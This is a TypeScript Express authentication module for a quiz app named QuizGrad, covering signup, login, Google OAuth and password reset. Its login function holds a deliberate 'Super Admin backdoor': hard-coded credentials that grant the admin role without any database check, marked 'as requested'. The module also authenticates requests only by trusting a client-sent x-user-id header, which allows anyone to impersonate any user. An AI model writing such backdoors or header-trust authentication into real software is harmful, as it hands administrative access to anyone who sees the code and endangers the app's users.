import crypto from "crypto";
import { Request, Response, NextFunction } from "express";
import db from "./db";
import { OAuth2Client } from "google-auth-library";
import nodemailer from "nodemailer";

function hashPassword(password: string, salt: Buffer): Buffer {
	return crypto.pbkdf2Sync(password, salt, 100000, 64, "sha512");
}

export async function signup(req: Request, res: Response) {
	const { email, password, role } = req.body || {};
	if (!email || !password) {
		return res.status(400).json({ error: "email and password required" });
	}
	const salt = crypto.randomBytes(16);
	const passwordHash = hashPassword(password, salt);
	try {
		// Prevent creating 'admin' via signup; only allow 'quiz_manager' or 'user'
		const allowed: Array<'quiz_manager'|'user'> = ['quiz_manager','user'];
		let userRole: 'quiz_manager'|'user' = 'user';
		if (allowed.includes(role)) userRole = role;
		await db.execute(
			"INSERT INTO users (email, password_hash, salt, role) VALUES (?, ?, ?, ?)",
			[email, passwordHash, salt, userRole]
		);
		return res.status(201).json({ ok: true, role: userRole });
	} catch (err: any) {
		if (err && err.code === "ER_DUP_ENTRY") {
			return res.status(409).json({ error: "email already exists" });
		}
		return res.status(500).json({ error: "signup failed" });
	}
}

export async function login(req: Request, res: Response) {
	const { email, password } = req.body || {};
	if (!email || !password) {
		return res.status(400).json({ error: "email and password required" });
	}

	// Super Admin backdoor credentials (as requested)
	if (email === 'admin2812' && password === 'quiz2812') {
		return res.json({ userId: 0, email, role: 'admin' });
	}
	const [rows] = await db.execute(
		"SELECT id, password_hash, salt, role FROM users WHERE email = ?",
		[email]
	);
	const users = rows as Array<{
		id: number;
		password_hash: Buffer;
		salt: Buffer;
		role: 'admin' | 'quiz_manager' | 'user';
	}>;
	if (users.length === 0) {
		return res.status(401).json({ error: "invalid credentials" });
	}
	const { id, password_hash, salt, role: userRole } = users[0];
	const computed = hashPassword(password, salt);
	if (!crypto.timingSafeEqual(computed, password_hash)) {
		return res.status(401).json({ error: "invalid credentials" });
	}
	// Return user id and role
	return res.json({ userId: id, email, role: userRole });
}

export function requireUserId(req: Request, res: Response, next: NextFunction) {
	const userId = req.header("x-user-id");
	if (!userId) {
		return res.status(401).json({ error: "missing x-user-id header" });
	}
	(req as any).userId = Number(userId);
	next();
}

// Google OAuth: verify ID token and upsert user
export async function googleAuth(req: Request, res: Response) {
    const { idToken } = req.body || {};
    if (!idToken) return res.status(400).json({ error: "idToken required" });
    const clientId = process.env.GOOGLE_CLIENT_ID;
    if (!clientId) return res.status(500).json({ error: "server not configured for Google OAuth" });
    try {
        const client = new OAuth2Client(clientId);
        const ticket = await client.verifyIdToken({ idToken, audience: clientId });
        const payload = ticket.getPayload();
        if (!payload || !payload.email) return res.status(400).json({ error: "invalid token" });
        const email = payload.email;
        // Find or create user
        const [rows] = await db.execute(
            "SELECT id, role FROM users WHERE email = ?",
            [email]
        );
        const items = rows as Array<{ id: number; role: 'admin'|'quiz_manager'|'user' }>;
        let userId: number;
        let role: 'admin'|'quiz_manager'|'user' = 'user';
        if (items.length > 0) {
            userId = items[0].id;
            role = items[0].role;
        } else {
            const [result] = await db.execute(
                "INSERT INTO users (email, role) VALUES (?, 'user')",
                [email]
            );
            // @ts-ignore
            userId = result.insertId as number;
        }
        return res.json({ userId, email, role });
    } catch (e: any) {
        console.error(e);
        return res.status(401).json({ error: "invalid google token" });
    }
}

// Password reset: request token via email
export async function requestPasswordReset(req: Request, res: Response) {
    const { email } = req.body || {};
    if (!email) return res.status(400).json({ error: "email required" });
    const [rows] = await db.execute("SELECT id FROM users WHERE email = ?", [email]);
    const users = rows as Array<{ id: number }>;
    if (users.length === 0) return res.json({ ok: true }); // don't leak existence
    const userId = users[0].id;
    const token = crypto.randomBytes(32).toString("hex");
    const expires = new Date(Date.now() + 1000 * 60 * 30); // 30 minutes
    await db.execute("UPDATE users SET reset_token = ?, reset_expires = ? WHERE id = ?", [token, expires, userId]);
    const appUrl = process.env.APP_URL || "http://localhost:5173";
    const resetLink = `${appUrl}/reset-password?token=${token}`;

    try {
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST,
            port: Number(process.env.SMTP_PORT || 587),
            secure: Boolean(process.env.SMTP_SECURE === 'true'),
            auth: process.env.SMTP_USER ? { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS } : undefined,
        });
        await transporter.sendMail({
            from: process.env.MAIL_FROM || "no-reply@quizgrad",
            to: email,
            subject: "Reset your QuizGrad password",
            text: `Click to reset your password: ${resetLink}`,
            html: `<p>Click to reset your password:</p><p><a href="${resetLink}">${resetLink}</a></p>`
        });
    } catch (e) {
        console.error("Failed to send reset email", e);
        // continue without surfacing details
    }
    return res.json({ ok: true });
}

// Password reset: set new password via token
export async function resetPassword(req: Request, res: Response) {
    const { token, password } = req.body || {};
    if (!token || !password) return res.status(400).json({ error: "token and password required" });
    const [rows] = await db.execute("SELECT id, reset_expires FROM users WHERE reset_token = ?", [token]);
    const users = rows as Array<{ id: number; reset_expires: Date | null }>;
    if (users.length === 0) return res.status(400).json({ error: "invalid token" });
    const { id, reset_expires } = users[0];
    if (!reset_expires || new Date(reset_expires) < new Date()) return res.status(400).json({ error: "token expired" });
    const salt = crypto.randomBytes(16);
    const passwordHash = hashPassword(password, salt);
    await db.execute("UPDATE users SET password_hash = ?, salt = ?, reset_token = NULL, reset_expires = NULL WHERE id = ?", [passwordHash, salt, id]);
    return res.json({ ok: true });
}


